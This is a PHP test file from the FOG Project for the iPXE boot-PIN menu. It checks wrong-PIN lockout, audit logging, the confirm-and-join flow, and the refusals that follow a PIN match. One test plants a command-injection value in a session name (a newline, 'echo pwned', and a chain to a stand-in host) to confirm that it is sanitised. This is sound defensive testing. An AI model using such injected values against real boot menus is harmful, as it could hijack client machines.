<?php
/**
 * The iPXE side of a boot PIN: what the menu says and does with one.
 *
 * #2213. Runs the REAL IpxeBootMenu::bootPin() against a fake database, with
 * the two records a PIN stands for handed in through _pinParties(). It reads
 * the script that comes out and the audit rows that go in:
 *
 *   - a wrong PIN is refused, audited as denied, and the PIN variable cleared;
 *   - an empty entry is refused and not counted;
 *   - six wrong PINs lock the client, and the locked answer is audited with
 *     the key;
 *   - a right PIN is answered with the confirm menu, and creates no task;
 *   - the confirm post joins as the REQUESTER, with a bootpin.used audit row;
 *   - a requester who lost the permission, or a session that ended, is
 *     refused plainly and is not counted as a wrong PIN;
 *   - the confirm menu cannot be made to run a command by a session name.
 *
 * Usage: php tests/boot-pin-menu.test.php
 * Exit status 0 = pass, 1 = fail.
 *
 * PHP version 7.4+
 *
 * @category Tests
 * @package  FOGProject
 * @author   Tom Elliott <tommygunsster@gmail.com>
 * @license  http://opensource.org/licenses/gpl-3.0 GPLv3
 * @link     https://fogproject.org
 */

use FOG\Boot\IpxeBootMenu;
use FOG\Items\Host;
use FOG\Items\Image;
use FOG\Items\MulticastSession;
use FOG\Items\User;

require __DIR__ . '/lib/fog-test-harness.php';

FogTestHarness::boot('boot-pin-menu');
$db = FogTestHarness::fakeDb();
$t = new FogChecks();

/**
 * A registered host, no database behind it.
 */
class MenuPinHost extends Host
{
    public function isValid()
    {
        return true;
    }

    public function get($key = '')
    {
        return '';
    }
}

/**
 * A requester whose permissions the test sets.
 */
class MenuPinUser extends User
{
    /** @var bool */
    public $valid = true;

    public function isValid()
    {
        return $this->valid;
    }

    public function isAPIOnly()
    {
        return false;
    }

    public function get($key = '')
    {
        return 'name' === $key ? 'tech.admin' : (('id' === $key) ? 5 : '');
    }
}

/**
 * The session's image.
 */
class MenuPinImage extends Image
{
    public function get($key = '')
    {
        return 'name' === $key ? 'win11 base (v2)' : '';
    }
}

/**
 * A session the test sets the name and state of.
 */
class MenuPinSession extends MulticastSession
{
    /** @var string */
    public $sessName = 'Lab 3 morning';
    /** @var bool */
    public $open = true;
    /** @var int */
    public $shut = 0;

    public function isValid()
    {
        return true;
    }

    public function isJoinable()
    {
        return $this->open;
    }

    public function get($key = '')
    {
        $map = [
            'name' => $this->sessName,
            'stateID' => 1,
            'shutdown' => $this->shut,
            'id' => 12
        ];
        return $map[$key] ?? '';
    }

    public function getImage()
    {
        return new MenuPinImage();
    }
}

/**
 * The menu, with the joins recorded and the records handed in.
 */
class MenuPinMenu extends IpxeBootMenu
{
    /** @var array */
    public $joins = [];
    /** @var MenuPinUser */
    public $requester;
    /** @var MenuPinSession */
    public $session;

    public function multijoin($msid, $username = null)
    {
        $this->joins[] = [$msid, $username];
    }

    protected function _pinParties(array $row)
    {
        return [$this->requester, $this->session];
    }
}

/**
 * The pieces bootPin() reads and writes, in memory.
 */
class MenuPinWorld
{
    /** @var array hash => PIN row */
    public $pins = [];
    /** @var array key => ['count' => int, 'until' => ?string] */
    public $fails = [];
    /** @var array bound values of each audit row written */
    public $audit = [];

    /**
     * Sets one property. A method, so a static analyzer does not narrow the
     * property to the literal and then call every later read a constant.
     *
     * @param string $name  the property
     * @param mixed  $value its new value
     *
     * @return void
     */
    public function setField($name, $value)
    {
        $this->$name = $value;
    }
}

$world = new MenuPinWorld();
$db->responder = function ($sql, $p) use ($world) {
    $p = (array)$p;
    if (false !== strpos($sql, 'INSERT INTO `auditLog`')) {
        $world->audit[] = $p;
        return [];
    }
    if (0 === strpos($sql, 'SELECT `bpfKey` FROM `bootPinFailures`')) {
        $r = $world->fails[$p[':key']] ?? null;
        return $r && null !== $r['until'] && $r['until'] > $p[':now']
            ? ['bpfKey' => $p[':key']]
            : [];
    }
    if (0 === strpos($sql, 'SELECT `bpID`,`bpScope`')) {
        return $world->pins[$p[':hash']] ?? [];
    }
    if (0 === strpos($sql, 'INSERT INTO `bootPinFailures`')
        && false !== strpos($sql, 'ON DUPLICATE KEY UPDATE')
    ) {
        // Every attempt here is inside one window, so counting and locking
        // is all that matters. The window and the SQL are the store test's.
        $r = $world->fails[$p[':key']] ?? ['count' => 0, 'until' => null];
        $r['count']++;
        if ($r['count'] >= $p[':limit']) {
            $r['until'] = $p[':until'];
        }
        $world->fails[$p[':key']] = $r;
        return [];
    }
    return null;
};

/**
 * Makes a live PIN row in the fake.
 *
 * @param string $pin the digits
 *
 * @return void
 */
function livePin($pin)
{
    global $world;
    $world->pins[hash('sha256', $pin)] = [
        'bpID' => 9,
        'bpScope' => 'session',
        'bpTargetID' => 12,
        'bpCreatedBy' => 5,
        'bpExpires' => '2099-01-01 00:00:00'
    ];
}

/**
 * Runs bootPin() as one POST and returns the script it printed.
 *
 * @param array  $post the posted fields
 * @param object $menu the menu under test
 * @param string $ip   the client address
 *
 * @return string
 */
function postPin(array $post, $menu, $ip = '10.0.0.1')
{
    $_POST = $post + ['mac0' => $GLOBALS['postMac']];
    $_GET = [];
    FogTestHarness::setStatic('FOGBase', 'remoteaddr', $ip);
    ob_start();
    $menu->bootPin();
    return (string)ob_get_clean();
}

/**
 * A menu whose requester and session are in good order.
 *
 * @return MenuPinMenu
 */
function newMenu()
{
    $m = (new \ReflectionClass(MenuPinMenu::class))
        ->newInstanceWithoutConstructor();
    $p = new \ReflectionProperty(IpxeBootMenu::class, '_booturl');
    $p->setAccessible(true);
    $p->setValue($m, 'http://fog.test/fog');
    $m->requester = new MenuPinUser();
    $m->session = new MenuPinSession();
    return $m;
}

/**
 * The audit rows of one type.
 *
 * @param string $type the Audit type
 *
 * @return array each row's bound values
 */
function auditRows($type)
{
    global $world;
    return array_values(array_filter($world->audit, function ($r) use ($type) {
        return in_array($type, $r, true);
    }));
}

/**
 * Do any of a row's values contain this text?
 *
 * @param array  $row  the bound values
 * @param string $text the text
 *
 * @return bool
 */
function rowHas(array $row, $text)
{
    foreach ($row as $v) {
        if (false !== strpos((string)$v, $text)) {
            return true;
        }
    }
    return false;
}

/**
 * Sets the permissions user 5, the requester, holds.
 *
 * @param array $perms permission strings
 *
 * @return void
 */
function setPerms(array $perms)
{
    FogTestHarness::setStatic('Authorization', '_permCache', [5 => $perms]);
    // The registry reads the task type ids off the server; can() refuses a
    // tasktype.<id> the registry does not list.
    FogTestHarness::setStatic('Authorization', '_taskTypes', [8 => 'Multi-Cast']);
}
setPerms(['task.task', 'tasktype.8']);

FogTestHarness::setStatic('FOGBase', 'Host', new MenuPinHost());
$postMac = 'AA:BB:CC:DD:EE:01';

// ---------------------------------------------------------------------------
// Wrong, empty, locked.
// ---------------------------------------------------------------------------
$out = postPin(['bootpin' => '', 'sessionPinJoin' => 1], newMenu());
$t->check('an empty entry asks again', false !== strpos($out, 'echo Enter the PIN.'));
$t->check('and clears the PIN variable', false !== strpos($out, 'clear bootpin'));
$t->check('and counts nothing', 0 === count($world->fails));
$t->check('and writes no audit row', 0 === count($world->audit));

$out = postPin(['bootpin' => '111111', 'sessionPinJoin' => 1], newMenu());
$t->check('a wrong PIN says so', false !== strpos($out, 'echo That PIN is not valid.'));
$t->check('and clears the PIN variable', false !== strpos($out, 'clear bootpin'));
$t->check('and does not print the PIN', false === strpos($out, '111111'));
$rej = auditRows('bootpin.rejected');
$t->check('and audits one bootpin.rejected row', 1 === count($rej));
$t->check(
    'denied, from the boot-pin source',
    1 === count($rej) && in_array('denied', $rej[0], true)
    && in_array('boot-pin', $rej[0], true)
);
$t->check(
    'the rejected row names the MAC and not the PIN',
    1 === count($rej) && rowHas($rej[0], 'aa:bb:cc:dd:ee:01')
    && !rowHas($rej[0], '111111')
);

for ($i = 0; $i < 4; $i++) {
    postPin(['bootpin' => '111111', 'sessionPinJoin' => 1], newMenu());
}
$out = postPin(['bootpin' => '111111', 'sessionPinJoin' => 1], newMenu());
$t->check('the 6th attempt is answered as locked out', false !== strpos($out, 'Too many wrong PINs'));
$locked = auditRows('bootpin.rejected');
$last = end($locked);
$t->check(
    'the locked audit row names the key',
    is_array($last) && rowHas($last, 'locked out: ip:10.0.0.1')
);
livePin('424242');
$out = postPin(['bootpin' => '424242', 'sessionPinJoin' => 1], newMenu());
$t->check(
    'a locked client is refused even with a right PIN',
    false !== strpos($out, 'Too many wrong PINs') && false === strpos($out, 'menu Join')
);

// ---------------------------------------------------------------------------
// A right PIN, from another client: confirm, then join.
// ---------------------------------------------------------------------------
$postMac = 'AA:BB:CC:DD:EE:02';
$world->setField('audit', []);
$menu = newMenu();
$out = postPin(['bootpin' => '424242', 'sessionPinJoin' => 1], $menu, '10.0.0.7');
$t->check('a right PIN gets the confirm menu', false !== strpos($out, 'menu Join this multicast session?'));
$t->check('no task is made yet', 0 === count($menu->joins));
$t->check('and nothing is audited as used yet', 0 === count(auditRows('bootpin.used')));
$lines = explode("\n", rtrim($out));
$t->check('the confirm names the session, as a menu gap', in_array('item --gap Multicast session: Lab 3 morning', $lines, true));
$t->check('and the image', in_array('item --gap Image: win11 base (v2)', $lines, true));
$t->check('and Reboot after the deploy', in_array('item --gap After the deploy: Reboot', $lines, true));
$menuAt = array_search('menu Join this multicast session?', $lines, true);
$firstChoice = array_search('item --key j pinjoin Join', $lines, true);
$gapAts = array_keys(preg_grep('/^item --gap/', $lines));
$t->check(
    'every fact is INSIDE the menu: after `menu`, before the first choosable item',
    false !== $menuAt && false !== $firstChoice && 4 === count($gapAts)
    && min($gapAts) > $menuAt && max($gapAts) < $firstChoice
);
$t->check(
    'and none is an echo, which `menu` would clear off the screen',
    0 === count(preg_grep('/^echo (Multicast session|Image|After the deploy)/', $lines))
);
$t->check('Join is the default choice', in_array('choose --default pinjoin pinchoice || goto pinback', $lines, true));
$joinAt = array_search(':pinjoin', $lines, true);
$backAt = array_search(':pinback', $lines, true);
$bootAt = array_search(':bootme', $lines, true);
$t->check(
    'the script has :pinjoin, :pinback and :bootme in that order',
    false !== $joinAt && $joinAt < $backAt && $backAt < $bootAt
);
$joinBlock = array_slice($lines, (int)$joinAt, (int)$backAt - (int)$joinAt);
$backBlock = array_slice($lines, (int)$backAt, (int)$bootAt - (int)$backAt);
$t->check(
    'Join re-posts the PIN with the confirm flag',
    in_array('param bootpin ${bootpin}', $joinBlock, true)
    && in_array('param sessionPinConfirm 1', $joinBlock, true)
);
$t->check('the script posts no username or password', 0 === count(preg_grep('/username|password/', $lines)));
$t->check('Join goes to :bootme', in_array('goto bootme', $joinBlock, true));
$t->check('Back clears the PIN', in_array('clear bootpin', $backBlock, true));
$t->check(
    'Back posts no PIN and no confirm flag',
    0 === count(preg_grep('/bootpin|sessionPinConfirm/', array_diff($backBlock, ['clear bootpin', ':pinback'])))
);
$t->check(
    'both blocks post the MAC and the arch',
    in_array('param mac0 ${net0/mac}', $joinBlock, true)
    && in_array('param mac0 ${net0/mac}', $backBlock, true)
    && in_array('param arch ${arch}', $joinBlock, true)
    && in_array('param arch ${arch}', $backBlock, true)
);
$t->check(
    'the script ends with the chain to boot.php',
    'chain -ar http://fog.test/fog/ipxe/boot.php##params' === end($lines)
);
$t->check('the PIN is not printed', false === strpos($out, '424242'));

$menu = newMenu();
$menu->session->shut = 1;
$out = postPin(['bootpin' => '424242', 'sessionPinJoin' => 1], $menu, '10.0.0.7');
$t->check('a session set to shut down says Shutdown', false !== strpos($out, 'item --gap After the deploy: Shutdown'));

// The name is typed by whoever made the session. It must not carry a command.
$menu = newMenu();
$menu->session->sessName = "evil\necho pwned && chain http://x/a || \${username}";
$out = postPin(['bootpin' => '424242', 'sessionPinJoin' => 1], $menu, '10.0.0.7');
$nameLines = preg_grep('/^item --gap Multicast session:/', explode("\n", $out));
$t->check(
    'a session name cannot add a line, a command separator or a variable',
    1 === count($nameLines)
    && 1 === preg_match(
        '/^item --gap Multicast session: [A-Za-z0-9 ._()+,@-]*$/',
        (string)reset($nameLines)
    )
    && 0 === count(preg_grep('/^echo pwned/', explode("\n", $out)))
    && false === strpos($out, 'chain http://x/a')
    && false === strpos($out, '${username}')
);

// Confirm: joins as the requester.
$world->setField('audit', []);
$menu = newMenu();
$out = postPin(['bootpin' => '424242', 'sessionPinConfirm' => 1], $menu, '10.0.0.7');
$t->check('the confirm post joins once', 1 === count($menu->joins));
$t->check('the join is for the PIN\'s session', 12 === ($menu->joins[0][0] ?? 0));
$t->check('and runs as the requester, not as a typed username', 'tech.admin' === ($menu->joins[0][1] ?? ''));
$t->check('the PIN variable is cleared before the join', false !== strpos($out, 'clear bootpin'));
$used = auditRows('bootpin.used');
$t->check('one bootpin.used audit row', 1 === count($used));
$t->check(
    'created by the requester, from the boot-pin source, naming the MAC',
    1 === count($used) && in_array('tech.admin', $used[0], true)
    && in_array('boot-pin', $used[0], true)
    && rowHas($used[0], 'aa:bb:cc:dd:ee:02')
);

// ---------------------------------------------------------------------------
// Use-time refusals after the hash matched: plain, and not counted.
// ---------------------------------------------------------------------------
$before = $world->fails['ip:10.0.0.7']['count'] ?? 0;
$world->setField('audit', []);
// The real Authorization::can(), over a permission cache the test fills.
setPerms(['tasktype.8']);
$menu = newMenu();
$out = postPin(['bootpin' => '424242', 'sessionPinConfirm' => 1], $menu, '10.0.0.7');
$t->check('a requester who lost task.task is refused', false !== strpos($out, 'may no longer start multicast tasks'));
$t->check('and nothing is joined', 0 === count($menu->joins));

setPerms(['task.task']);
$menu = newMenu();
$out = postPin(['bootpin' => '424242', 'sessionPinConfirm' => 1], $menu, '10.0.0.7');
$t->check('a requester who lost the Multi-Cast task type is refused', false !== strpos($out, 'may no longer start multicast tasks') && 0 === count($menu->joins));
setPerms(['task.task', 'tasktype.8']);

$menu = newMenu();
$menu->requester->valid = false;
$out = postPin(['bootpin' => '424242', 'sessionPinConfirm' => 1], $menu, '10.0.0.7');
$t->check(
    'a requester who was deleted is refused',
    false !== strpos($out, 'may no longer start multicast tasks') && 0 === count($menu->joins)
);

$menu = newMenu();
$menu->session->open = false;
$out = postPin(['bootpin' => '424242', 'sessionPinConfirm' => 1], $menu, '10.0.0.7');
$t->check(
    'a session that can no longer be joined is refused',
    false !== strpos($out, 'That session can no longer be joined.') && 0 === count($menu->joins)
);

$menu = newMenu();
$menu->session->sessName = '';
$out = postPin(['bootpin' => '424242', 'sessionPinConfirm' => 1], $menu, '10.0.0.7');
$t->check(
    'a canceled session (blank name) is refused',
    false !== strpos($out, 'That session can no longer be joined.') && 0 === count($menu->joins)
);
$refused = auditRows('bootpin.rejected');
$t->check(
    'each refusal after a match names its reason and says it was not counted',
    5 === count($refused)
    && 3 === count(array_filter($refused, function ($r) {
        return rowHas($r, 'requester lost permission to start multicast tasks');
    }))
    && 2 === count(array_filter($refused, function ($r) {
        return rowHas($r, 'session not joinable');
    }))
    && 5 === count(array_filter($refused, function ($r) {
        return rowHas($r, 'matched but refused')
            && rowHas($r, 'not counted as a wrong PIN');
    }))
);
$t->check(
    'the refusal row does not carry the PIN',
    0 === count(array_filter($refused, function ($r) {
        return rowHas($r, '424242');
    }))
);
$t->check(
    'the refusals are audited as rejected and are not counted as wrong PINs',
    5 === count(auditRows('bootpin.rejected'))
    && $before === ($world->fails['ip:10.0.0.7']['count'] ?? 0)
);

$t->finish();
